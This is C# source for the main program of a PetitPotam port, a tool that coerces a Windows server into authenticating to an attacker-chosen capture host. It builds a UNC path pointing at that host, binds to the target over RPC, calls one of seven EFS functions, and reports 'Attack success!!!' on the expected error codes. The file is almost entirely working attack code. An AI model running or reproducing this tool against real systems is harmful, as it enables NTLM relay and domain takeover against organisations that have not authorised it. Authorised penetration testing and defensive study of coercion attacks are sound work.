// PetitPotam C# - EFS RPC coercion tool
// Port of the original C++ PetitPotam by topotam (@topotam77)
// Usage: PetitPotam.exe <captureServerIP> <targetServerIP> <EFS-API-to-use>

using System;

namespace PetitPotam.CSharp
{
    internal static class Program
    {
        private const int ERROR_BAD_NETPATH = 53;
        private const int ERROR_ACCESS_DENIED = 5;

        private static void PrintUsage()
        {
            Console.WriteLine("Usage: PetitPotam.exe <captureServerIP> <targetServerIP> <EFS-API-to-use>");
            Console.WriteLine();
            Console.WriteLine("Valid EFS APIs are:");
            Console.WriteLine("1: EfsRpcOpenFileRaw (fixed with CVE-2021-36942)");
            Console.WriteLine("2: EfsRpcEncryptFileSrv");
            Console.WriteLine("3: EfsRpcDecryptFileSrv");
            Console.WriteLine("4: EfsRpcQueryUsersOnFile");
            Console.WriteLine("5: EfsRpcQueryRecoveryAgents");
            Console.WriteLine("6: EfsRpcRemoveUsersFromFile");
            Console.WriteLine("7: EfsRpcAddUsersToFile");
        }

        public static int Main(string[] args)
        {
            if (args == null || args.Length != 3)
            {
                PrintUsage();
                return 1;
            }

            string captureServerIp = args[0];
            string targetServerIp = args[1];
            string apiArg = args[2];

            int apiNumber;
            if (!int.TryParse(apiArg, out apiNumber) || apiNumber < 1 || apiNumber > 7)
            {
                PrintUsage();
                return 1;
            }

            // UNC path to trigger authentication toward the capture server
            string uncPath = string.Format("\\\\{0}\\test\\topotam.exe", captureServerIp);

            Console.WriteLine("PetitPotam - EFS RPC coercion");
            Console.WriteLine("Capture server: {0}", captureServerIp);
            Console.WriteLine("Target server:  {0}", targetServerIp);
            Console.WriteLine("EFS API:       {0}", apiNumber);
            Console.WriteLine("UNC path:       {0}", uncPath);
            Console.WriteLine();

            IntPtr binding = IntPtr.Zero;
            try
            {
                Console.WriteLine("Binding to target...");
                binding = RpcBinding.Bind(targetServerIp);
                if (binding == IntPtr.Zero)
                {
                    Console.WriteLine("Bind failed.");
                    return 1;
                }
                Console.WriteLine("Bind OK. Calling EFS RPC...");

                int hr = EfsRpcClient.Invoke(binding, uncPath, apiNumber);

                if (hr == -1)
                {
                    Console.WriteLine("RPC call threw an exception (e.g. server unreachable, auth failure).");
                    Console.WriteLine("Did not receive expected output. Attack might have failed.");
                    return 1;
                }

                Console.WriteLine("RPC returned: {0} (0x{1:X8})", hr, (uint)hr);

                // Success for coercion: target tries to reach UNC and fails with expected errors
                int errorGroup = (apiNumber == 7) ? 2 : 1;
                if (errorGroup == 1 && hr == ERROR_BAD_NETPATH)
                {
                    Console.WriteLine("Attack success!!!");
                    return 0;
                }
                if (errorGroup == 2 && hr == ERROR_ACCESS_DENIED)
                {
                    Console.WriteLine("Attack success!!!");
                    return 0;
                }

                Console.WriteLine("Did not receive expected output. Attack might have failed.");
                return 1;
            }
            finally
            {
                RpcBinding.Free(ref binding);
            }
        }
    }
}
